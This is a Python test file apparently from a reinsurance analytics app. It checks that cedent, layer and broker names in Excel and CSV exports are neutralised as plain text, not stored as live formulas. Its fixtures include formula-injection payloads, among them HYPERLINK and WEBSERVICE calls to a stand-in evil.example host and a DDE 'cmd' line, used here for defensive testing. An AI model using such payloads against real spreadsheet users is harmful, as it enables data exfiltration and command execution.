"""Security: user text in Excel and CSV exports is never stored as a live formula.

A cedent, layer or programme name such as ``=HYPERLINK(...)`` must reach the
spreadsheet as plain text. The workbook's own formulas and real numbers
(negative ones included) must be left exactly as they were.
"""

from __future__ import annotations

import csv
import io
import re
from types import SimpleNamespace as NS

import openpyxl
import pytest

from app.models.enums import NodeType, ProgrammeStatus
from app.services.exports import build_portfolio_csv
from app.services.spreadsheet_safety import SafeCsvWriter, csv_safe, excel_text_cell, starts_like_formula
from app.services.tearsheet_excel import build_programme_tearsheet_excel

# Every hostile value carries its own SECX tag, so each one can be found again in the output.
HOSTILE = {
    "cedent": '=HYPERLINK("http://evil.example/?"&B2,"SECX_CEDENT")',
    "programme": "=1+1+SECX_PROGRAMME",
    "underwriter": "@SUM(1+1)*SECX_UW",
    "broker": "+cmd|' /C calc'!A0 SECX_BROKER",
    "programme_id": "-2+3+SECX_PID",
    "layer_label": '=WEBSERVICE("http://evil.example/SECX_LAYER")',
    "source_label": "\t=1+1 SECX_SOURCE",
    "vendor": "=SECX_VENDOR()",
    "native_sim": "=SECX_NATIVE",
    "book_sim": "\r=SECX_BOOK",
    "source_format": "@SECX_FORMAT",
    "rate_line": "=SECX_RATE_LINE",
    "line_basis": "=SECX_BASIS",
    "note": "=SECX_NOTE",
    "rp_label": "=SECX_REGION_PERIL",
    "cover_layer": "=SECX_COVER_LAYER",
    "cover_programme": "-SECX_COVER_PROGRAMME",
    "deal_layer": "+SECX_DEAL_LAYER",
    "fit_peril": "=SECX_PERIL",
    "fit_vendor": "=SECX_FITVENDOR",
    "yoy_vendor": "=SECX_YOYVENDOR()",
    "yoy_node": "=SECX_YOYNODE",
}
# Matched by tag, because a workbook reload turns a carriage return into a line feed.
TAGS = {key: re.search(r"SECX_[A-Z_]+", value).group(0) for key, value in HOSTILE.items()}


def _programme(names: dict[str, str]) -> NS:
    layer = NS(
        node_id="L1",
        node_type=NodeType.OCC_XL,
        label=names["layer_label"],
        params={"occLimit": 50.0, "occAttachment": 60.0, "depositPremium": 12.0},
    )
    source = NS(node_id="S1", node_type=NodeType.PRICING_OUTPUT, label=names["source_label"], params={})
    return NS(
        programme_id=names["programme_id"],
        cedent_name=names["cedent"],
        programme_name=names["programme"],
        treaty_year=2027,
        renewal_period="J27",
        underwriter=names["underwriter"],
        broker=names["broker"],
        status=ProgrammeStatus.QUOTED,
        is_hedge=False,
        currency="USD",
        signed_line=0.5,
        written_line=0.5,
        estimated_signed_line=None,
        sim_set_id="sim-sec",
        graph=NS(nodes=[layer, source], edges=[NS(source="L1", target="S1")]),
        model_views=[
            NS(
                vendor=names["vendor"],
                native_sim_set_id=names["native_sim"],
                book_sim_set_id=names["book_sim"],
                source_format=names["source_format"],
            )
        ],
    )


def _dag_eval(names: dict[str, str]) -> NS:
    def metrics(el: float) -> list[NS]:
        return [
            NS(
                node_id="L1",
                node_type=NodeType.OCC_XL,
                node_label=names["layer_label"],
                el=el,
                sd=4.0,
                expected_rip=-0.75,  # a real negative number: must stay numeric
                ep_points=[NS(return_period=250.0, tvar=40.0)],
                pricing=NS(technical_price=10.0),
            ),
            NS(
                node_id="S1",
                node_type=NodeType.PRICING_OUTPUT,
                node_label=names["source_label"],
                el=el,
                sd=4.0,
                expected_rip=0.0,
                ep_points=[],
                pricing=None,
            ),
        ]

    return NS(
        graph_version=3,
        manifest=NS(manifest_id="man-sec-1"),
        views={"UNADJUSTED": metrics(2.5), "ADJUSTED": metrics(3.0)},
    )


def _deal_analytics(names: dict[str, str]) -> NS:
    ep_pt = NS(return_period=250.0, oep=20.0, oep_tvar=25.0, aep=22.0, aep_tvar=27.0)
    side = NS(
        premium=12.0,
        expected_loss=3.0,
        expected_rip=0.5,
        ep_curve=[ep_pt],
        ep_by_region_peril=[
            NS(label=names["rp_label"], key="US-FL-WS", aal=2.0, sd=1.0, ep_points=[NS(return_period=250.0, aep=5.0, aep_tvar=6.0)])
        ],
        ep_by_peril=[],
    )
    net = NS(
        ep_deltas=[
            NS(return_period=250.0, aep_b=100.0, aep_a=104.0, aep_tvar_b=120.0, aep_tvar_a=125.0, oep_b=90.0, oep_a=93.0)
        ],
        portfolio_roc=NS(without_expected_profit=10.0, with_expected_profit=9.0, series=[]),
    )
    current = NS(
        net_line=net,
        covers=[NS(layer_name=names["cover_layer"], programme_name=names["cover_programme"], cost_line=1.0, added_el_line=0.5)],
        layers=[NS(layer_name=names["deal_layer"], profit_line=-2.5, added_el_line=0.1, retro_cost_line=0.2)],
    )
    view = NS(programme_full=side, programme_line=side, current=current, planned=NS(net_line=NS(delta_profit=-1.5)))
    return NS(
        line_basis_label=names["line_basis"],
        currency="USD",
        limitations=[names["note"]],
        views={"ADJUSTED": view},
    )


def _fits(names: dict[str, str]) -> list[NS]:
    return [
        NS(
            layer_id="L1",
            peril=names["fit_peril"],
            primary_vendor=names["fit_vendor"],
            extra_models=[],
            rollup_baseline_el_100_m=3.0,
            cat_model_el_100_m=3.0,
            unadjusted_el_100_m=2.5,
            unadjusted_weight=0.0,
            cat_model_weight=1.0,
            hist_burn_el_100_m=None,
            hist_burn_weight=0.0,
            pareto_el_100_m=None,
            pareto_weight=0.0,
        )
    ]


def _yoy(names: dict[str, str]) -> NS:
    total = NS(aal=3.0, ep_points=[NS(return_period=250.0, oep=20.0, oep_tvar=25.0, aep=22.0, aep_tvar=27.0)])
    return NS(
        prior_programme_id=None,
        prior_programme_name=None,
        prior_treaty_year=None,
        treaty_year=2027,
        return_periods=[250.0],
        selected_node_label=names["yoy_node"],
        all_perils=[],
        peril_labels={},
        all_region_perils=[],
        vendors=[NS(vendor=names["yoy_vendor"], current=NS(total=total, by_peril=[], by_region_peril=[]), prior=None)],
    )


def _build_workbook(names: dict[str, str]) -> openpyxl.Workbook:
    raw = build_programme_tearsheet_excel(
        _programme(names),
        _dag_eval(names),
        rate_line=names["rate_line"],
        deal_analytics=_deal_analytics(names),
        experience_fits=_fits(names),
        model_yoy_unadj=_yoy(names),
        model_yoy_adj=_yoy(names),
    )
    return openpyxl.load_workbook(io.BytesIO(raw), data_only=False)


def _cells(wb: openpyxl.Workbook):
    for ws in wb:
        for row in ws.iter_rows():
            for cell in row:
                if cell.value is not None:
                    yield ws.title, cell


# ── Excel tear-sheet (c-injection-4, c-probe-12) ───────────────────────────────


def test_hostile_names_are_stored_as_text_in_every_tab_of_the_tearsheet():
    wb = _build_workbook(HOSTILE)
    found: dict[str, int] = {}
    for sheet, cell in _cells(wb):
        value = cell.value
        if not isinstance(value, str) or "SECX_" not in value:
            continue
        # Never a formula, whatever cell or tab the user text landed in.
        assert cell.data_type == "s", f"{sheet}!{cell.coordinate} is live: {value!r}"
        for key, tag in TAGS.items():
            if tag in value:
                found[key] = found.get(key, 0) + 1

    # Every user-controlled field was written somewhere, so every one was checked above.
    assert sorted(found) == sorted(HOSTILE)

    # The text is unchanged (no stray quote in the cell), and Excel is told to keep it as text.
    exec_ws = wb["Executive Summary"]
    by_value = {c.value: c for row in exec_ws.iter_rows() for c in row if isinstance(c.value, str)}
    for key in ("cedent", "programme", "underwriter", "broker", "programme_id", "rate_line"):
        cell = by_value[HOSTILE[key]]
        assert cell.data_type == "s"
        assert cell.quotePrefix is True


def test_no_formula_cell_carries_user_text_and_the_real_formulas_are_still_live():
    wb = _build_workbook(HOSTILE)
    formulas: dict[str, list[str]] = {}
    for sheet, cell in _cells(wb):
        if cell.data_type == "f":
            formulas.setdefault(sheet, []).append(str(cell.value))

    every = [f for fs in formulas.values() for f in fs]
    for bad in ("SECX", "HYPERLINK", "WEBSERVICE", "cmd|", "evil.example"):
        assert not any(bad in f for f in every)

    # The workbook's own formulas are an intended feature and must survive.
    layer = formulas["Layer Structure"]
    assert any(f.startswith("=SUM(") for f in layer)
    assert any(f.startswith("=E") and "*G" in f for f in layer)  # Our Limit = Limit x Share
    assert any("'Layer Structure'!" in f or "'Marginal & RoC'!" in f for f in formulas["Executive Summary"])
    assert any("SUMIF(" in f for f in formulas["Experience Mix"])
    assert any("*10000" in f or "ISNUMBER(" in f for f in formulas["Marginal & RoC"])
    assert any("1/A" in f for f in formulas["Model EP YoY (Unadj)"])
    assert len(every) >= 60


def test_real_numbers_stay_numbers_including_negative_ones():
    wb = _build_workbook(HOSTILE)
    numeric = [cell.value for _sheet, cell in _cells(wb) if cell.data_type == "n"]
    assert -0.75 in numeric  # Expected RIP on the layer row
    assert -2.5 in numeric  # layer profit at line
    assert -1.5 in numeric  # planned net profit change
    assert 50.0 in numeric and 12.0 in numeric
    assert not any(isinstance(v, str) for v in numeric)


def test_ordinary_names_are_written_exactly_as_before():
    plain = {key: f"Acme {key.replace('_', ' ').title()} Re" for key in HOSTILE}
    wb = _build_workbook(plain)
    seen = set()
    for _sheet, cell in _cells(wb):
        if isinstance(cell.value, str):
            for key, text in plain.items():
                if cell.value == text:
                    seen.add(key)
                    assert cell.data_type == "s"
                    assert cell.quotePrefix is False
    # Fields that are written on their own (not inside a longer sentence) come back unchanged.
    assert {"cedent", "programme", "underwriter", "broker", "programme_id", "layer_label", "rate_line"} <= seen
    assert any(cell.data_type == "f" for _sheet, cell in _cells(wb))


# ── Shared helper ──────────────────────────────────────────────────────────────


@pytest.mark.parametrize(
    "value",
    ["=1+1", "+1", "-1+2", "@SUM(A1)", "\t=1", "\r=1", "\n=1", "  =1+1", " @x", "\uff1d1+1", "=", "-"],
)
def test_formula_like_text_is_recognised(value: str):
    assert starts_like_formula(value)
    assert csv_safe(value) == "'" + value


@pytest.mark.parametrize(
    "value",
    ["Acme Re", "a=b", "1-in-250 VaR ($M)", "US-FL-WS", "", "unknown", "50m xs 60m", -5.0, -5, 0, 12.5, None, True],
)
def test_ordinary_text_and_numbers_are_left_alone(value):
    assert not starts_like_formula(value)
    assert csv_safe(value) is value


def test_excel_text_cell_forces_string_type_only_for_text():
    ws = openpyxl.Workbook().active
    hostile = excel_text_cell(ws.cell(row=1, column=1, value="=1+1"))
    assert (hostile.value, hostile.data_type, hostile.quotePrefix) == ("=1+1", "s", True)
    plain = excel_text_cell(ws.cell(row=2, column=1, value="Acme Re"))
    assert (plain.value, plain.data_type, plain.quotePrefix) == ("Acme Re", "s", False)
    number = excel_text_cell(ws.cell(row=3, column=1, value=-12.5))
    assert (number.value, number.data_type) == (-12.5, "n")
    # An untouched formula is still a formula: the guard is opt-in per cell.
    formula = ws.cell(row=4, column=1, value="=SUM(A1:A3)")
    assert formula.data_type == "f"


# ── Portfolio CSV (c-injection-4, c-probe-12) ──────────────────────────────────


def _rollup(cedent: str, layer: str, programme_id: str, portfolio: str) -> NS:
    return NS(
        portfolio_name=portfolio,
        view=NS(value="ADJUSTED"),
        currency="USD",
        num_trials=100_000,
        manifest=NS(
            manifest_id="man-sec-csv",
            output_hash="abc123",
            engine_version="1.0.0",
            breadcrumb=[NS(entity_type="CONTRACT", entity_id=programme_id, label=cedent, version="3", content_hash=None)],
        ),
        total_capital=160.0,
        deployed_collateral=80.0,
        capital_utilization_pct=50.0,
        capital_headroom_m=80.0,
        include_hedges=True,
        gross_premium=20.0,
        hedge_premium=2.0,
        net_premium=18.0,
        expected_rip=0.5,
        loss_data_incomplete=False,
        expected_loss=6.0,
        expected_hedge_recovery=1.0,
        expected_profit=-3.25,
        mean_roc_pct=-1.5,
        no_event_roc_pct=11.0,
        break_even_prob_pct=80.0,
        return_on_tvar_pct=4.0,
        portfolio_var_250=60.0,
        portfolio_tvar_250=75.0,
        cotvar_sum_check_diff=0.0,
        ep_curve=[NS(return_period=250.0, probability=0.004, oep=50.0, oep_tvar=60.0, aep=55.0, aep_tvar=65.0)],
        guidelines=[NS(label="1-in-100", threshold_roc_pct=-25.0, actual_roc_pct=-12.0, passed=True)],
        layer_allocations=[
            NS(
                programme_id=programme_id,
                cedent_name=cedent,
                layer_name=layer,
                is_hedge=False,
                limit=50.0,
                premium=12.0,
                signed_line=0.5,
                no_loss_data=False,
                el=3.0,
                expected_rip=0.5,
                standalone_tvar_250=20.0,
                euler_cotvar_250=-4.5,
                diversification_credit_pct=10.0,
                marginal_roc_pct=-2.0,
            )
        ],
    )


def _csv_rows(text: str) -> list[list[str]]:
    return list(csv.reader(io.StringIO(text)))


def _allocation_row(rows: list[list[str]]) -> list[str]:
    start = next(i for i, row in enumerate(rows) if row and row[0] == "Programme ID")
    return rows[start + 1]


def test_portfolio_csv_neutralises_hostile_names_and_keeps_numbers():
    cedent = '=HYPERLINK("http://evil.example/?"&B2,"Click")'
    rows = _csv_rows(build_portfolio_csv(_rollup(cedent, "+1+1", "@prog", "=cmd|' /C calc'!A0")))

    alloc = _allocation_row(rows)
    assert alloc[0] == "'@prog"
    assert alloc[1] == "'" + cedent
    assert alloc[2] == "'+1+1"
    assert ["Portfolio", "'=cmd|' /C calc'!A0"] in rows
    # Real numbers are untouched, negative ones included.
    assert float(alloc[10]) == -4.5
    assert float(alloc[12]) == -2.0
    assert ["Expected Profit ($M)", "-3.25"] in rows
    assert ["Mean ROC (%)", "-1.5"] in rows
    assert ["1-in-100", "-25.0", "-12.0", "PASS"] in rows

    # Nothing in the file starts like a formula unless it is a plain number.
    for row in rows:
        for field in row:
            if field[:1] in ("=", "+", "-", "@", "\t", "\r"):
                float(field)


def test_portfolio_csv_is_unchanged_for_ordinary_names():
    rows = _csv_rows(build_portfolio_csv(_rollup("Acme Re", "50m xs 60m", "prog-1a2b3c4d", "Main Book")))
    alloc = _allocation_row(rows)
    assert alloc[:4] == ["prog-1a2b3c4d", "Acme Re", "50m xs 60m", "Long"]
    assert ["Portfolio", "Main Book"] in rows
    assert ["CONTRACT", "prog-1a2b3c4d", "Acme Re", "3", ""] in rows
    assert not any(field.startswith("'") for row in rows for field in row)


def test_safe_csv_writer_quotes_only_risky_text():
    buf = io.StringIO()
    writer = SafeCsvWriter(buf)
    writer.writerow(["=1+1", -5.0, "-5", "ok", None, 7, "a,b"])
    assert _csv_rows(buf.getvalue()) == [["'=1+1", "-5.0", "'-5", "ok", "", "7", "a,b"]]
